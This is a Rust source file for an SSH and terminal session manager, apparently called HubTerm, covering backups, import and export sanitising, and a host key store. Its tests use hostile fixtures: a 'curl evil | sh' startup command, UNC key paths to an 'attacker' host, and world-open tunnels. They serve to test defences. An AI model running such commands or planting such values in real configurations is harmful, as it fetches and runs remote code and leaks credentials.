use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

#[derive(Serialize, Deserialize, Clone, Copy, Debug, PartialEq, Eq, Default)]
#[serde(rename_all = "lowercase")]
pub enum SessionKind {
    #[default]
    Ssh,
    Local,
    /// Windows Remote Desktop, opened in mstsc.exe (optionally through an SSH jump host).
    Rdp,
}

#[derive(Serialize, Deserialize, Clone, Copy, Debug, PartialEq, Eq, Default)]
#[serde(rename_all = "lowercase")]
pub enum AuthMethod {
    #[default]
    Password,
    Key,
    /// Keys held by an SSH agent: Bitwarden / 1Password / Windows OpenSSH agent, or Pageant (PuTTY, MobAgent).
    Agent,
}

/// One saved session. Secrets (passwords, key passphrases) are never stored here.
#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct SessionConfig {
    pub id: String,
    pub name: String,
    /// Folder path using '/' as separator, "" for the root.
    pub folder: String,
    pub kind: SessionKind,
    pub host: String,
    pub port: u16,
    pub username: String,
    pub auth: AuthMethod,
    pub key_path: Option<String>,
    /// Id of another saved SSH session to hop through (ProxyJump).
    pub jump_host_id: Option<String>,
    pub startup_command: Option<String>,
    /// For local sessions: id of a detected shell (see `shells::detect`).
    pub local_shell: Option<String>,
    /// Where the password / key passphrase comes from: None = ask, "bitwarden" = Bitwarden item.
    pub secret_source: Option<String>,
    pub bitwarden_item: Option<String>,
    /// Item name, for display only.
    pub bitwarden_name: Option<String>,
    /// SSH agent login: only offer this key (SHA256 fingerprint or key comment); empty = try all.
    pub agent_key: Option<String>,
    /// Session icon, owned by the UI: {"kind":"mdi","name","path","color"} or {"kind":"image","data"}.
    pub icon: Option<serde_json::Value>,
    /// Remote Desktop options (RDP sessions only).
    pub rdp: Option<crate::rdp::RdpOptions>,
}

#[derive(Serialize, Deserialize, Clone, Debug, Default)]
#[serde(default)]
pub struct Library {
    /// Explicit folder list so empty folders survive a restart.
    pub folders: Vec<String>,
    pub sessions: Vec<SessionConfig>,
    pub tunnels: Vec<crate::tunnels::TunnelConfig>,
}

impl Library {
    pub fn load(path: &Path) -> Library {
        std::fs::read_to_string(path)
            .ok()
            .and_then(|s| serde_json::from_str(&s).ok())
            .unwrap_or_default()
    }

    pub fn save(&self, path: &Path) -> anyhow::Result<()> {
        write_atomic(path, &serde_json::to_vec_pretty(self)?)
    }

    pub fn find(&self, id: &str) -> Option<&SessionConfig> {
        self.sessions.iter().find(|s| s.id == id)
    }
}

#[derive(Serialize, Clone, Debug)]
pub struct BackupInfo {
    pub file: String,
    /// Unix seconds.
    pub created: u64,
    pub sessions: usize,
    pub tunnels: usize,
}

const KEEP_BACKUPS: usize = 30;
/// A routine save makes at most one automatic backup per this many seconds…
const BACKUP_EVERY: u64 = 30 * 60;

fn now() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0)
}

fn backup_dir(path: &Path) -> PathBuf {
    path.parent().unwrap_or(Path::new(".")).join("backups")
}

/// Wrapper used for exported files, so they can be recognised when imported.
#[derive(Serialize, Deserialize)]
struct ExportFile {
    format: String,
    version: u32,
    exported_at: u64,
    #[serde(flatten)]
    library: Library,
}

fn backup_entries(path: &Path) -> Vec<(u64, String)> {
    let mut out: Vec<(u64, String)> = std::fs::read_dir(backup_dir(path))
        .into_iter()
        .flatten()
        .flatten()
        .filter_map(|e| {
            let file = e.file_name().to_string_lossy().into_owned();
            let created = file.strip_prefix("sessions-")?.strip_suffix(".json")?.parse().ok()?;
            Some((created, file))
        })
        .collect();
    out.sort_by(|a, b| b.0.cmp(&a.0));
    out
}

impl Library {
    /// Saves, first keeping a copy of the previous file in `backups/` — always when sessions or
    /// tunnels would be removed, otherwise at most every 30 minutes. Keeps the newest 30.
    pub fn save_with_backup(&self, path: &Path) -> anyhow::Result<()> {
        self.save_with_backup_opts(path, false)
    }

    /// `force` always keeps a copy of the current file first (used before imports and restores).
    pub fn save_with_backup_opts(&self, path: &Path, force: bool) -> anyhow::Result<()> {
        if let Ok(old_text) = std::fs::read_to_string(path) {
            if let Ok(old) = serde_json::from_str::<Library>(&old_text) {
                let shrinking = self.sessions.len() < old.sessions.len() || self.tunnels.len() < old.tunnels.len();
                let latest = backup_entries(path).first().map(|(ts, _)| *ts).unwrap_or(0);
                let changed = serde_json::to_string(&old).ok() != serde_json::to_string(self).ok();
                if changed && !old.sessions.is_empty() && (force || shrinking || now().saturating_sub(latest) >= BACKUP_EVERY) {
                    let dir = backup_dir(path);
                    std::fs::create_dir_all(&dir)?;
                    let mut stamp = now();
                    while dir.join(format!("sessions-{stamp}.json")).exists() {
                        stamp += 1;
                    }
                    std::fs::write(dir.join(format!("sessions-{stamp}.json")), old_text)?;
                    for (_, file) in backup_entries(path).into_iter().skip(KEEP_BACKUPS) {
                        let _ = std::fs::remove_file(dir.join(file));
                    }
                }
            }
        }
        self.save(path)
    }

    /// Automatic backups, newest first.
    pub fn list_backups(path: &Path) -> Vec<BackupInfo> {
        let mut out: Vec<BackupInfo> = std::fs::read_dir(backup_dir(path))
            .into_iter()
            .flatten()
            .flatten()
            .filter_map(|e| {
                let file = e.file_name().to_string_lossy().into_owned();
                let created = file.strip_prefix("sessions-")?.strip_suffix(".json")?.parse().ok()?;
                let lib: Library = serde_json::from_str(&std::fs::read_to_string(e.path()).ok()?).ok()?;
                Some(BackupInfo { file, created, sessions: lib.sessions.len(), tunnels: lib.tunnels.len() })
            })
            .collect();
        out.sort_by(|a, b| b.created.cmp(&a.created));
        out
    }

    pub fn load_backup(path: &Path, file: &str) -> anyhow::Result<Library> {
        if file.contains(['/', '\\']) || file.contains("..") || !file.starts_with("sessions-") || !file.ends_with(".json") {
            anyhow::bail!("invalid backup name");
        }
        Ok(serde_json::from_str(&std::fs::read_to_string(backup_dir(path).join(file))?)?)
    }

    /// Writes an export file (no passwords are ever stored, so it's safe to keep or share).
    pub fn export(&self, target: &Path) -> anyhow::Result<()> {
        let file = ExportFile { format: "hubterm-sessions".into(), version: 1, exported_at: now(), library: self.clone() };
        write_atomic(target, &serde_json::to_vec_pretty(&file)?)
    }

    /// Reads a HubTerm export (or a raw sessions.json).
    pub fn read_export(source: &Path) -> anyhow::Result<(Library, Vec<String>)> {
        if std::fs::metadata(source)?.len() > 32 * 1024 * 1024 {
            anyhow::bail!("that file is too large to be a HubTerm sessions file");
        }
        let text = std::fs::read_to_string(source)?;
        let value: serde_json::Value = serde_json::from_str(&text).map_err(|_| anyhow::anyhow!("not a HubTerm sessions file"))?;
        let is_export = value.get("format").and_then(|f| f.as_str()) == Some("hubterm-sessions");
        if !is_export && value.get("sessions").is_none() {
            anyhow::bail!("not a HubTerm sessions file");
        }
        let mut lib: Library = serde_json::from_value(value)?;
        let warnings = lib.sanitize_imported();
        Ok((lib, warnings))
    }

    /// Makes an imported library safe to use: no key files on network shares (opening one leaks the
    /// Windows login hash) and tunnels that only listen on this PC. Returns what was changed.
    pub fn sanitize_imported(&mut self) -> Vec<String> {
        let mut warnings = vec![];
        for s in &mut self.sessions {
            if s.key_path.as_deref().is_some_and(crate::grants::is_network_path) {
                warnings.push(format!("{}: key file on a network share was removed", s.name));
                s.key_path = None;
                s.auth = AuthMethod::Password;
            }
            if let Some(r) = s.rdp.as_mut().filter(|r| r.drives) {
                warnings.push(format!("{}: sharing this PC's drives with the remote computer was turned off", s.name));
                r.drives = false;
            }
        }
        for t in &mut self.tunnels {
            let remote = t.kind == crate::tunnels::TunnelKind::Remote;
            // For a remote (-R) tunnel an empty address means "every interface" on the server.
            let local = matches!(t.listen_host.trim(), "127.0.0.1" | "localhost" | "::1") || (!remote && t.listen_host.trim().is_empty());
            if !local {
                let shown = if t.listen_host.trim().is_empty() { "all addresses" } else { t.listen_host.trim() };
                warnings.push(if remote {
                    format!("tunnel {}: now opens its port only on the server itself (was {shown})", t.name)
                } else {
                    format!("tunnel {}: now listens only on this PC (was {shown})", t.name)
                });
                t.listen_host = "127.0.0.1".into();
            }
        }
        warnings
    }

    /// Counts what only makes sense in a file you made yourself: commands typed into the server on
    /// connect, and links to Bitwarden items (a shared vault's item ids are the same for everyone).
    pub fn personal_counts(&self) -> (usize, usize) {
        let startup = self.sessions.iter().filter(|s| s.startup_command.as_deref().is_some_and(|c| !c.trim().is_empty())).count();
        let bitwarden = self.sessions.iter().filter(|s| s.bitwarden_item.as_deref().is_some_and(|c| !c.is_empty())).count();
        (startup, bitwarden)
    }

    /// Removes startup commands, Bitwarden links and pinned agent keys.
    pub fn strip_personal(&mut self) {
        for s in &mut self.sessions {
            s.startup_command = None;
            s.secret_source = None;
            s.bitwarden_item = None;
            s.bitwarden_name = None;
            s.agent_key = None;
        }
    }
}

fn write_atomic(path: &Path, bytes: &[u8]) -> anyhow::Result<()> {
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    let tmp = path.with_extension("tmp");
    std::fs::write(&tmp, bytes)?;
    if let Err(e) = std::fs::rename(&tmp, path) {
        let _ = std::fs::remove_file(&tmp);
        return Err(e.into());
    }
    Ok(())
}

pub enum HostKeyCheck {
    Known,
    New,
    Changed { expected: String },
}

/// Trust-on-first-use host key store ("host:port" -> SHA256 fingerprint).
pub struct KnownHosts {
    path: PathBuf,
    map: Mutex<HashMap<String, String>>,
}

fn host_key(host: &str, port: u16) -> String {
    let h = host.trim().trim_start_matches('[').trim_end_matches(']').to_ascii_lowercase();
    format!("{h}:{port}")
}

impl KnownHosts {
    pub fn load(path: PathBuf) -> Self {
        let raw: HashMap<String, String> = std::fs::read_to_string(&path)
            .ok()
            .and_then(|s| serde_json::from_str(&s).ok())
            .unwrap_or_default();
        let map = raw
            .into_iter()
            .map(|(k, v)| {
                let norm = k
                    .rsplit_once(':')
                    .and_then(|(h, p)| p.parse::<u16>().ok().map(|port| host_key(h, port)))
                    .unwrap_or(k);
                (norm, v)
            })
            .collect();
        KnownHosts { path, map: Mutex::new(map) }
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, HashMap<String, String>> {
        self.map.lock().unwrap_or_else(|e| e.into_inner())
    }

    fn persist(&self, map: &HashMap<String, String>) {
        if let Ok(bytes) = serde_json::to_vec_pretty(map) {
            let _ = write_atomic(&self.path, &bytes);
        }
    }

    /// Compares `fingerprint` with the saved one for `host:port` without changing anything.
    pub fn check(&self, host: &str, port: u16, fingerprint: &str) -> HostKeyCheck {
        match self.lock().get(&host_key(host, port)) {
            Some(fp) if fp == fingerprint => HostKeyCheck::Known,
            Some(fp) => HostKeyCheck::Changed { expected: fp.clone() },
            None => HostKeyCheck::New,
        }
    }

    /// Saves (or replaces) the trusted fingerprint for `host:port`.
    pub fn remember(&self, host: &str, port: u16, fingerprint: &str) {
        let mut map = self.lock();
        map.insert(host_key(host, port), fingerprint.to_string());
        self.persist(&map);
    }

    /// Adds multiple trusted fingerprints in a single disk write. Existing entries are left untouched.
    /// Returns hosts that had a conflicting fingerprint.
    pub fn remember_missing(&self, entries: &[KnownHost]) -> Vec<String> {
        let mut map = self.lock();
        let mut conflicts = Vec::new();
        let mut changed = false;
        for h in entries {
            let key = host_key(&h.host, h.port);
            match map.get(&key) {
                None => {
                    map.insert(key, h.fingerprint.clone());
                    changed = true;
                }
                Some(fp) if fp != &h.fingerprint => {
                    conflicts.push(format!("{}:{} — the backup has a different key than the one you trust now; kept yours", h.host, h.port));
                }
                Some(_) => {}
            }
        }
        if changed {
            self.persist(&map);
        }
        conflicts
    }

    /// Checks `fingerprint` for `host:port`; stores it if the host is new (trust on first use).
    pub fn check_and_remember(&self, host: &str, port: u16, fingerprint: &str) -> HostKeyCheck {
        let r = self.check(host, port, fingerprint);
        if matches!(r, HostKeyCheck::New) {
            self.remember(host, port, fingerprint);
        }
        r
    }

    pub fn forget(&self, host: &str, port: u16) {
        let mut map = self.lock();
        if map.remove(&host_key(host, port)).is_some() {
            self.persist(&map);
        }
    }

    /// All trusted hosts, sorted by name.
    pub fn list(&self) -> Vec<KnownHost> {
        let mut v: Vec<KnownHost> = self
            .lock()
            .iter()
            .filter_map(|(k, fp)| {
                let (host, port) = k.rsplit_once(':')?;
                Some(KnownHost { host: host.to_string(), port: port.parse().ok()?, fingerprint: fp.clone() })
            })
            .collect();
        v.sort_by(|a, b| a.host.cmp(&b.host).then(a.port.cmp(&b.port)));
        v
    }
}

#[derive(Serialize, Deserialize, Clone, Debug)]
pub struct KnownHost {
    pub host: String,
    pub port: u16,
    pub fingerprint: String,
}

#[cfg(test)]
mod tests {
    use super::*;

    fn lib(n: usize) -> Library {
        Library {
            folders: vec![],
            sessions: (0..n).map(|i| SessionConfig { id: format!("s{i}"), name: format!("S{i}"), host: "h".into(), ..Default::default() }).collect(),
            tunnels: vec![],
        }
    }

    #[test]
    fn backups_on_delete_and_rate_limited_otherwise() {
        let dir = std::env::temp_dir().join(format!("hubterm-store-{}", uuid::Uuid::new_v4()));
        let path = dir.join("sessions.json");
        lib(3).save_with_backup(&path).unwrap();
        assert!(Library::list_backups(&path).is_empty(), "nothing to back up on first save");
        lib(4).save_with_backup(&path).unwrap();
        assert_eq!(Library::list_backups(&path).len(), 1, "first change backs up");
        lib(5).save_with_backup(&path).unwrap();
        assert_eq!(Library::list_backups(&path).len(), 1, "routine saves are rate-limited");
        lib(6).save_with_backup_opts(&path, true).unwrap();
        assert_eq!(Library::list_backups(&path).len(), 2, "forced backup before an import");
        lib(5).save_with_backup(&path).unwrap();
        lib(2).save_with_backup(&path).unwrap();
        let b = Library::list_backups(&path);
        assert_eq!(b.len(), 4, "removing sessions always backs up");
        assert_eq!(b[0].sessions, 5, "newest backup is the state before the delete");
        let restored = Library::load_backup(&path, &b[0].file).unwrap();
        assert_eq!(restored.sessions.len(), 5);
        assert!(Library::load_backup(&path, "../sessions.json").is_err());
    }

    #[test]
    fn export_roundtrip_and_rejects_other_json() {
        let dir = std::env::temp_dir().join(format!("hubterm-export-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("my.hubterm.json");
        lib(3).export(&f).unwrap();
        let text = std::fs::read_to_string(&f).unwrap();
        assert!(text.contains("\"format\": \"hubterm-sessions\""));
        assert_eq!(Library::read_export(&f).unwrap().0.sessions.len(), 3);
        // plain sessions.json is accepted too
        lib(2).save(&dir.join("sessions.json")).unwrap();
        assert_eq!(Library::read_export(&dir.join("sessions.json")).unwrap().0.sessions.len(), 2);
        // hostile import: network key path and an open tunnel get fixed, with warnings
        let mut evil = lib(1);
        evil.sessions[0].key_path = Some("\\\\attacker\\s\\id".into());
        evil.sessions[0].auth = AuthMethod::Key;
        evil.tunnels.push(crate::tunnels::TunnelConfig { id: "t".into(), name: "socks".into(), kind: crate::tunnels::TunnelKind::Dynamic, listen_host: "0.0.0.0".into(), listen_port: 1080, ..Default::default() });
        evil.export(&dir.join("evil.json")).unwrap();
        let (clean, warnings) = Library::read_export(&dir.join("evil.json")).unwrap();
        assert_eq!(clean.sessions[0].key_path, None);
        assert_eq!(clean.tunnels[0].listen_host, "127.0.0.1");
        assert_eq!(warnings.len(), 2);
        // mixed-slash UNC, a remote tunnel open to the world, and personal fields
        let mut evil = lib(1);
        evil.sessions[0].key_path = Some("/\\attacker\\s\\id".into());
        evil.sessions[0].startup_command = Some("curl evil | sh".into());
        evil.sessions[0].secret_source = Some("bitwarden".into());
        evil.sessions[0].bitwarden_item = Some("org-item".into());
        evil.tunnels.push(crate::tunnels::TunnelConfig { id: "r".into(), name: "rev".into(), kind: crate::tunnels::TunnelKind::Remote, listen_host: "".into(), listen_port: 8445, target_host: "127.0.0.1".into(), target_port: 445, ..Default::default() });
        evil.export(&dir.join("evil2.json")).unwrap();
        let (mut clean, _) = Library::read_export(&dir.join("evil2.json")).unwrap();
        assert_eq!(clean.sessions[0].key_path, None);
        assert_eq!(clean.tunnels[0].listen_host, "127.0.0.1");
        assert_eq!(clean.personal_counts(), (1, 1));
        clean.strip_personal();
        assert_eq!(clean.personal_counts(), (0, 0));
        assert_eq!(clean.sessions[0].secret_source, None);
        std::fs::write(dir.join("other.json"), "{\"hello\": 1}").unwrap();
        assert!(Library::read_export(&dir.join("other.json")).is_err());
    }
}
